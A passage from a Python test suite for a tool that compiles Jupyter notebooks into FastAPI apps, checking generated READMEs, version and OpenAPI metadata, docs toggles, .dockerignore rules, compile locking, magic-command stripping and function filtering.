    # say to cd there first, or `docker compose up` finds no compose file.
    assert "cd generated  # skip if you are already inside it\ndocker compose up --build" in readme
    assert (output_dir / "docker-compose.yml").is_file()


def test_compiler_pipeline_readme_reflects_only_and_exclude_filtering(tmp_path):
    """The README's own endpoint list must reflect what this compile
    actually exposes -- the same functions/only/exclude-filtered list
    generate_fastapi_code itself compiles into endpoints -- not every
    function the notebook happens to define.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def subtract(a: int, b: int) -> int:\n    return a - b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir), only=["add"])

    readme = (output_dir / "README.md").read_text(encoding="utf-8")
    assert "`POST /add`" in readme
    assert "`POST /subtract`" not in readme


def test_compiler_pipeline_bakes_source_notebook_sha256_into_info_endpoint(tmp_path):
    """A running deployed container had no way to self-report which exact
    notebook content actually produced it, short of cross-referencing
    this dashboard's own deploy/compile history externally -- GET /info
    now reports it directly, baked in at compile time.
    """
    import hashlib

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    expected_sha256 = hashlib.sha256(notebook_path.read_bytes()).hexdigest()

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
info = client.get("/info").json()
assert info["source_notebook_sha256"] == {expected_sha256!r}, info

print("SOURCE_NOTEBOOK_SHA256_INFO_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "SOURCE_NOTEBOOK_SHA256_INFO_E2E_OK" in proc.stdout


def test_compiler_pipeline_bakes_the_real_tool_version_into_generated_endpoints(tmp_path):
    """GET / and GET /info both previously reported a hardcoded "1.0.0"
    literal completely unrelated to which actual version of this tool
    compiled the app -- the same "two independent, inevitably-drifting
    hardcoded version literals" bug NOTEBOOK_TO_API_VERSION
    (backend/compiler.py) was already introduced to deduplicate for this
    dashboard's own GET /api/health and GET /, just never threaded
    through to the *generated* app's own identical two literals.
    """

    from backend.compiler import NOTEBOOK_TO_API_VERSION

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
root = client.get("/").json()
info = client.get("/info").json()
assert root["generator_version"] == {NOTEBOOK_TO_API_VERSION!r}, root
assert info["version"] == {NOTEBOOK_TO_API_VERSION!r}, info

print("NOTEBOOK_TO_API_VERSION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "NOTEBOOK_TO_API_VERSION_E2E_OK" in proc.stdout


def test_compiler_pipeline_bakes_the_real_tool_version_into_the_openapi_schema(tmp_path):
    """A third hardcoded "1.0.0" literal missed the first time this was
    fixed: the FastAPI(...) app object's own `version=` kwarg, which
    feeds directly into this app's own OpenAPI "info.version" --
    user-visible in every compiled app's own /docs (Swagger UI), and
    baked directly into whatever POST /api/export-openapi writes out
    (export_openapi_schema serializes app.openapi() unchanged).
    """

    from backend.compiler import NOTEBOOK_TO_API_VERSION

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from backend.exporters.openapi_exporter import export_openapi_schema
export_openapi_schema("generated/openapi.json", "generated")

import json
with open("generated/openapi.json") as f:
    schema = json.load(f)

assert schema["info"]["version"] == {NOTEBOOK_TO_API_VERSION!r}, schema["info"]

print("OPENAPI_INFO_VERSION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OPENAPI_INFO_VERSION_E2E_OK" in proc.stdout


def test_compiler_pipeline_openapi_schema_reports_a_configured_public_url(tmp_path):
    """Confirmed dead code before this fix: the FastAPI(...) constructor's
    own servers=[...] kwarg was silently discarded by custom_openapi,
    which never itself passed servers= to get_openapi(...) --
    app.openapi()["servers"] was never even a key in the resulting
    schema, no matter what NOTEBOOK_API_PUBLIC_URL was set to. Also
    confirms the env var itself is actually read at compiled-app import
    time (when a real deployment's own environment is in effect), not
    baked in at compile time on this dashboard.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import os
import sys

os.environ["NOTEBOOK_API_PUBLIC_URL"] = "https://api.example.com"

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app

schema = app.openapi()
assert schema["servers"] == [
    {{"url": "https://api.example.com", "description": "This deployment"}}
], schema.get("servers")

print("OPENAPI_SERVERS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OPENAPI_SERVERS_E2E_OK" in proc.stdout


def test_compiler_pipeline_docs_are_reachable_by_default(tmp_path):

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
assert client.get("/docs").status_code == 200
assert client.get("/redoc").status_code == 200
assert client.get("/openapi.json").status_code == 200

print("DOCS_ENABLED_BY_DEFAULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "DOCS_ENABLED_BY_DEFAULT_E2E_OK" in proc.stdout


def test_compiler_pipeline_disable_docs_hides_docs_but_not_the_rest_of_the_app(tmp_path):
    """NOTEBOOK_API_DISABLE_DOCS=true must 404 /docs, /redoc, and
    /openapi.json -- every request this app accepts is already
    authenticated via X-API-Key, but the schema and docs UI themselves
    were always served with no such requirement, exposing every
    endpoint's own name, parameters, and example payloads to anyone who
    could merely reach the deployment. Every other route (health, the
    real notebook-derived endpoints) must keep working, and this
    dashboard's own POST /api/export-openapi/export-sdk (which call
    app.openapi() directly, in-process, never through the disabled HTTP
    routes) must too.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import os
import sys

os.environ["NOTEBOOK_API_DISABLE_DOCS"] = "true"

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
assert client.get("/docs").status_code == 404
assert client.get("/redoc").status_code == 404
assert client.get("/openapi.json").status_code == 404
assert client.get("/health").status_code == 200

from backend.exporters.openapi_exporter import export_openapi_schema
export_openapi_schema("generated/openapi.json", "generated")

import json
with open("generated/openapi.json") as f:
    schema = json.load(f)
assert "paths" in schema and schema["paths"]

print("DISABLE_DOCS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "DISABLE_DOCS_E2E_OK" in proc.stdout


def test_compiler_pipeline_disable_docs_accepts_common_truthy_spellings(tmp_path):

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    for truthy_value in ("true", "TRUE", "1", "yes", "on"):

        workdir = tmp_path / f"workdir_{truthy_value}"
        workdir.mkdir()

        script = f"""
import os
import sys

os.environ["NOTEBOOK_API_DISABLE_DOCS"] = {truthy_value!r}

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
assert client.get("/docs").status_code == 404, {truthy_value!r}

print("TRUTHY_OK")
"""

        proc = subprocess.run(
            [sys.executable, "-c", script],
            cwd=str(workdir),
            capture_output=True,
            text=True,
            timeout=60,
        )

        assert proc.returncode == 0, f"{truthy_value}: " + proc.stdout + proc.stderr
        assert "TRUTHY_OK" in proc.stdout


def test_compiler_pipeline_dockerignore_excludes_a_real_exported_openapi_and_sdk(
    tmp_path,
):
    """End-to-end: compile a notebook, actually export its OpenAPI schema
    and SDK into the same output_dir (mirroring what POST
    /api/export-openapi + POST /api/export-sdk, or a real `deploy` run
    after them, would do), and confirm the generated .dockerignore's
    patterns actually match the real files that landed on disk -- not
    just that the right literal substrings appear somewhere in its text.
    """
    import fnmatch

    from backend.exporters.openapi_exporter import export_openapi_schema
    from backend.exporters.sdk_generator import generate_python_sdk

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(tmp_path)!r})

from backend.exporters.openapi_exporter import export_openapi_schema
from backend.exporters.sdk_generator import generate_python_sdk

export_openapi_schema({str(output_dir / "openapi.json")!r}, "generated")
generate_python_sdk(
    {str(output_dir / "openapi.json")!r},
    {str(output_dir / "sdk" / "python_client.py")!r},
)
"""
    proc = subprocess.run(
        [sys.executable, "-c", script], capture_output=True, text=True, timeout=30
    )
    assert proc.returncode == 0, proc.stdout + proc.stderr

    dockerignore_patterns = (
        (output_dir / ".dockerignore").read_text(encoding="utf-8").splitlines()
    )

    def is_ignored(relative_path):
        return any(
            fnmatch.fnmatch(relative_path, pattern)
            or relative_path.startswith(pattern)
            for pattern in dockerignore_patterns
        )

    assert is_ignored("openapi.json")
    assert is_ignored("sdk/python_client.py")
    # write_compile_metadata (backend/compiler.py) already wrote this
    # alongside app.py as part of compile_notebook above -- it must be
    # ignored too, since it's never read by the running app and its
    # "source_notebook" field is the compiling server's own filesystem
    # path.
    assert is_ignored(".compile_metadata.json")
    # docker-compose.yml (generate_docker_compose) is a real file
    # compile_notebook above already wrote alongside the Dockerfile --
    # a local-dev/deploy-tooling convenience file the running app never
    # reads, so it must be ignored the same way.
    assert (output_dir / "docker-compose.yml").is_file()
    assert is_ignored("docker-compose.yml")
    # kubernetes.yaml (generate_kubernetes_manifest) is the same kind of
    # deploy-tooling convenience file docker-compose.yml already is, just
    # for a Kubernetes cluster instead of a single host -- it must be
    # ignored for the identical reason.
    assert (output_dir / "kubernetes.yaml").is_file()
    assert is_ignored("kubernetes.yaml")
    # The actually-deployable artifacts must NOT be swept up by the same
    # patterns.
    assert not is_ignored("app.py")
    assert not is_ignored("requirements.txt")
    assert not is_ignored("runtime/notebook_module.py")


def test_compile_notebook_to_api_holds_compile_lock_for_its_whole_write_phase(
    tmp_path, monkeypatch
):
    """POST /api/compile runs as a plain `def` route, scheduled onto
    FastAPI's worker threadpool (see routes/upload.py) specifically so a
    slow compile doesn't block other requests -- which also means two
    overlapping compiles can now genuinely run in two different threads
    at once. Without COMPILE_LOCK serializing compile_notebook_to_api's
    multi-file write sequence, their writes could interleave into a
    corrupted, mismatched output directory.

    Verified directly: a second thread's non-blocking attempt to acquire
    COMPILE_LOCK must fail while the first compile is mid-write, and must
    succeed again once it finishes.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    entered_write = threading.Event()
    release_write = threading.Event()

    import backend.compiler as compiler_module

    original_write_runtime_module = compiler_module.write_runtime_module

    def blocking_write_runtime_module(code_cells, out_dir):
        entered_write.set()
        assert release_write.wait(timeout=5)
        return original_write_runtime_module(code_cells, out_dir)

    monkeypatch.setattr(
        compiler_module, "write_runtime_module", blocking_write_runtime_module
    )

    compile_thread = threading.Thread(
        target=compile_notebook_to_api,
        args=(str(notebook_path), str(output_dir / "app.py")),
    )
    compile_thread.start()

    assert entered_write.wait(timeout=5), "compile never reached its write phase"

    # COMPILE_LOCK must still be held by the compile in progress.
    assert COMPILE_LOCK.acquire(blocking=False) is False

    release_write.set()
    compile_thread.join(timeout=5)
    assert not compile_thread.is_alive()

    # Free again once the compile has finished.
    assert COMPILE_LOCK.acquire(blocking=False) is True
    COMPILE_LOCK.release()


def test_concurrent_compiles_to_the_same_output_dir_never_produce_a_mixed_result(
    tmp_path,
):
    """Confirmed exploitable before COMPILE_LOCK existed: compiling two
    different notebooks into the same output_dir from two threads at once
    (now possible -- see the test above) could leave app.py describing one
    notebook's function(s) while the runtime module actually holds a
    different notebook's code, since compile_notebook_to_api writes them
    as separate, non-atomic steps. With the lock in place, one compile
    always fully finishes before the other starts, so the final output
    must always match exactly one notebook end to end -- never a mix.
    """

    def _notebook(source):
        notebook = nbformat.v4.new_notebook()
        notebook.cells.append(nbformat.v4.new_code_cell(source))
        return notebook

    notebook_a_path = tmp_path / "a.ipynb"
    with open(notebook_a_path, "w", encoding="utf-8") as f:
        nbformat.write(
            _notebook("def add(a: int, b: int) -> int:\n    return a + b\n"), f
        )

    notebook_b_path = tmp_path / "b.ipynb"
    with open(notebook_b_path, "w", encoding="utf-8") as f:
        nbformat.write(
            _notebook("def multiply(a: int, b: int) -> int:\n    return a * b\n"), f
        )

    output_dir = tmp_path / "generated"
    output_path = str(output_dir / "app.py")

    threads = [
        threading.Thread(
            target=compile_notebook_to_api, args=(str(notebook_a_path), output_path)
        ),
        threading.Thread(
            target=compile_notebook_to_api, args=(str(notebook_b_path), output_path)
        ),
    ]

    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=10)
        assert not t.is_alive()

    app_source = (output_dir / "app.py").read_text(encoding="utf-8")
    runtime_source = (
        output_dir / "runtime" / "notebook_module.py"
    ).read_text(encoding="utf-8")

    if "/add" in app_source:
        assert "def add(" in runtime_source
        assert "def multiply(" not in runtime_source
        assert "/multiply" not in app_source
    else:
        assert "/multiply" in app_source
        assert "def multiply(" in runtime_source
        assert "def add(" not in runtime_source
        assert "/add" not in app_source


def test_compiler_pipeline_handles_magics_and_broken_cells(tmp_path):
    """A notebook with Jupyter magics/shell escapes, and a cell that is
    still unparseable after stripping them, must compile end-to-end
    instead of crashing, and must not lose imports detected in other,
    valid cells.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "%matplotlib inline\n"
            "!pip install pandas\n"
            "import pandas as pd\n\n"
            "def summarize(count: int) -> int:\n"
            "    return count * 2\n"
        )
    )
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "%%bash\necho this cell is not python"
        )
    )

    notebook_path = tmp_path / "magics.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    runtime_module = (
        output_dir / "runtime" / "notebook_module.py"
    ).read_text(encoding="utf-8")

    # The generated runtime module must itself be valid, importable Python.
    ast.parse(runtime_module)

    requirements = (output_dir / "requirements.txt").read_text(
        encoding="utf-8"
    )

    assert "pandas" in requirements


def test_compiler_pipeline_preserves_a_leading_modulo_continuation_line(tmp_path):
    """Confirmed exploitable before this fix: strip_magic_commands
    (backend/parser/notebook_parser.py) treated every physical line
    independently, with no awareness of Python's own lexical structure
    -- a long expression split across lines with the operator leading
    the continuation line (PEP 8's own recommended "break before binary
    operator" style) had its own leading "%" indistinguishable from a
    real top-level "%foo" IPython line magic, and got silently commented
    out. ast.parse still succeeds on the mutilated source (a bare
    "return (\\n    a\\n)" is valid Python), so nothing anywhere in the
    pipeline ever raised -- the compiled endpoint just silently computed
    the wrong result. Verified against a real compiled app via
    TestClient, not just the generated source text: POSTing {"a": 10,
    "b": 3} to the real endpoint must return the real `10 % 3 == 1`, not
    the wrong `10` the bug silently produced (the entire modulo
    discarded).
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def remainder(a: int, b: int) -> int:\n"
            "    total = (\n"
            "        a\n"
            "        % b\n"
            "    )\n"
            "    return total\n"
        )
    )

    notebook_path = tmp_path / "modulo.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
response = client.post(
    "/remainder", json={{"a": 10, "b": 3}},
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert response.status_code == 200, response.text
assert response.json() == {{"result": 1}}, response.json()

print("MODULO_CONTINUATION_LINE_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "MODULO_CONTINUATION_LINE_E2E_OK" in proc.stdout


def test_compiler_pipeline_preserves_a_backslash_continued_modulo_line(tmp_path):
    """The identical bug as
    test_compiler_pipeline_preserves_a_leading_modulo_continuation_line
    above, just continued via a trailing "\\" with no enclosing bracket
    at all instead -- a perfectly ordinary way to split a long expression
    without adding parens. strip_magic_commands' bracket-depth tracking
    never sees a bare "\\" (only an explicit "([{"/")]}" token), so it
    missed this case entirely before this fix: the continuation line's
    own leading "%" got silently commented out, discarding the entire
    modulo operation with no error anywhere. Verified against a real
    compiled app via TestClient, not just the generated source text.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def remainder(a: int, b: int) -> int:\n"
            "    total = a \\\n"
            "        % b\n"
            "    return total\n"
        )
    )

    notebook_path = tmp_path / "backslash_modulo.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
response = client.post(
    "/remainder", json={{"a": 10, "b": 3}},
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert response.status_code == 200, response.text
assert response.json() == {{"result": 1}}, response.json()

print("BACKSLASH_MODULO_CONTINUATION_LINE_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "BACKSLASH_MODULO_CONTINUATION_LINE_E2E_OK" in proc.stdout


def test_compiler_pipeline_does_not_expose_a_writefile_cells_own_function(tmp_path):
    """Confirmed exploitable before this fix: %%writefile writes its own
    cell body to a file instead of executing it in the notebook's own
    namespace -- a real Jupyter kernel never defines a function written
    this way at all, so a later cell calling it raises NameError. Before
    this fix, only the "%%writefile ..." line itself was commented out,
    leaving a syntactically-valid-Python body (the common real-world
    case) untouched and compiled straight into a real, working endpoint
    -- a fidelity gap between what the source notebook actually does and
    what got served, with no warning anywhere.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "%%writefile helper_module.py\n"
            "def greet(name: str) -> str:\n"
            "    return f'hello {name}'\n"
        )
    )
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )

    notebook_path = tmp_path / "writefile.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    app_source = (output_dir / "app.py").read_text(encoding="utf-8")

    assert '"/add"' in app_source
    assert "greet" not in app_source

    runtime_module = (
        output_dir / "runtime" / "notebook_module.py"
    ).read_text(encoding="utf-8")

    # The %%writefile cell's own body survives as inert, commented-out
    # text (the same "keep line numbers stable" treatment strip_magic_
    # commands already gives an ordinary magic line) -- what matters is
    # that it defines no live, callable top-level function.
    tree = ast.parse(runtime_module)
    top_level_function_names = {
        node.name for node in tree.body
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef))
    }
    assert "greet" not in top_level_function_names
    assert "add" in top_level_function_names


def test_compiler_pipeline_handles_a_leftover_introspection_query(tmp_path):
    """A cell left over from interactive exploration with a trailing
    ``func?``/``?func`` IPython introspection query (inline docstring/
    source lookup) must not lose the function(s) defined in that same
    cell -- before strip_magic_commands covered this syntax, `ast.parse`
    failed on the whole cell (it parses a cell as a single unit), so
    is_parseable_python dropped the entire cell, silently taking a
    perfectly good `train_model` down with it.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def train_model(epochs: int) -> str:\n"
            "    return f'trained for {epochs} epochs'\n\n"
            "train_model?\n"
        )
    )

    notebook_path = tmp_path / "introspection.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    runtime_module = (
        output_dir / "runtime" / "notebook_module.py"
    ).read_text(encoding="utf-8")

    ast.parse(runtime_module)
    assert "def train_model(epochs: int) -> str:" in runtime_module

    app_source = (output_dir / "app.py").read_text(encoding="utf-8")
    assert '@app.post("/train_model"' in app_source


def test_compiler_pipeline_does_not_expose_class_methods_or_nested_functions(
    tmp_path
):
    """A class method or a closure nested inside another function is not
    callable as a standalone module-level function, so it must not be
    turned into its own generated API endpoint.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "class Model:\n"
            "    def predict(self, x: int) -> int:\n"
            "        return x * 2\n\n"
            "def run(x: int) -> int:\n"
            "    def helper(y: int) -> int:\n"
            "        return y + 1\n"
            "    return helper(x)\n"
        )
    )

    notebook_path = tmp_path / "methods.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    assert '"/run"' in generated_app or "'/run'" in generated_app
    assert '"/predict"' not in generated_app
    assert '"/helper"' not in generated_app


def test_compiler_pipeline_deduplicates_functions_redefined_across_cells(
    tmp_path
):
    """Iteratively re-running a cell with a fixed version of the same
    function is a normal notebook workflow. The compiler must not
    register two conflicting routes for the same path -- FastAPI/Starlette
    would route every request to the *first*-registered one while the
    OpenAPI schema (dict-keyed by path) would document the *last*, so the
    served and documented behaviour would silently diverge.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
        )
    )
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n"
            "    # fixed version\n"
            "    return a + b + 1\n"
        )
    )

    notebook_path = tmp_path / "redefined.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    assert generated_app.count('"/add"') == 1
    assert generated_app.count("def add(") == 1


def _add_and_subtract_notebook(tmp_path, filename="add_subtract.ipynb"):
    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
            "\n"
            "def subtract(a: int, b: int) -> int:\n"
            "    return a - b\n"
        )
    )

    notebook_path = tmp_path / filename

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    return notebook_path


def test_filter_functions_by_name_only_keeps_just_the_named_functions():

    functions = [{"name": "add"}, {"name": "subtract"}]

    filtered = _filter_functions_by_name(functions, only=["add"], exclude=None)

    assert [f["name"] for f in filtered] == ["add"]


def test_filter_functions_by_name_exclude_drops_just_the_named_functions():

    functions = [{"name": "add"}, {"name": "subtract"}]

    filtered = _filter_functions_by_name(functions, only=None, exclude=["subtract"])

    assert [f["name"] for f in filtered] == ["add"]


def test_filter_functions_by_name_with_neither_returns_everything_unchanged():

    functions = [{"name": "add"}, {"name": "subtract"}]

    filtered = _filter_functions_by_name(functions, only=None, exclude=None)

    assert filtered is functions


def test_filter_functions_by_name_rejects_only_and_exclude_together():

    with pytest.raises(ValueError, match="can't both be given"):
        _filter_functions_by_name(
            [{"name": "add"}], only=["add"], exclude=["add"]
        )


def test_filter_functions_by_name_rejects_an_unknown_only_name():

    with pytest.raises(ValueError, match="not defined in this notebook"):
        _filter_functions_by_name(
            [{"name": "add"}], only=["nope"], exclude=None
        )


def test_filter_functions_by_name_rejects_an_unknown_exclude_name():

    with pytest.raises(ValueError, match="not defined in this notebook"):
        _filter_functions_by_name(
            [{"name": "add"}], only=None, exclude=["nope"]
        )


def test_extract_private_function_names_matches_a_directive_immediately_above_a_def():

    code_cells = [
        "# notebook-to-api: private\ndef helper(x):\n    return x\n"
    ]

    assert _extract_private_function_names(code_cells) == {"helper"}


def test_extract_private_function_names_tolerates_blank_lines_between_directive_and_def():

    code_cells = [
        "# notebook-to-api: private\n\n\ndef helper(x):\n    return x\n"
    ]

    assert _extract_private_function_names(code_cells) == {"helper"}


def test_extract_private_function_names_tolerates_a_directive_stacked_above_it():
    """Confirmed exploitable before this: a "private" directive stacked
    with any other "# notebook-to-api: ..." directive on the same
    function (unlike a blank line) fell outside this pattern's own
    stacking allowance and silently failed to match at all -- the
    function still compiled into a public endpoint, with nothing to
    indicate its own "private" directive had been ignored.
    """

    code_cells = [
        "# notebook-to-api: private\n# notebook-to-api: tag Admin\n"
        "def helper(x):\n    return x\n"
    ]

    assert _extract_private_function_names(code_cells) == {"helper"}


def test_extract_private_function_names_matches_an_async_def():

    code_cells = [
        "# notebook-to-api: private\nasync def helper(x):\n    return x\n"
    ]

    assert _extract_private_function_names(code_cells) == {"helper"}


def test_extract_private_function_names_ignores_a_directive_with_no_following_def():

    code_cells = [
        "# notebook-to-api: private\nx = 1\n"
    ]

    assert _extract_private_function_names(code_cells) == set()


def test_extract_private_function_names_ignores_an_unrelated_comment():

    code_cells = [
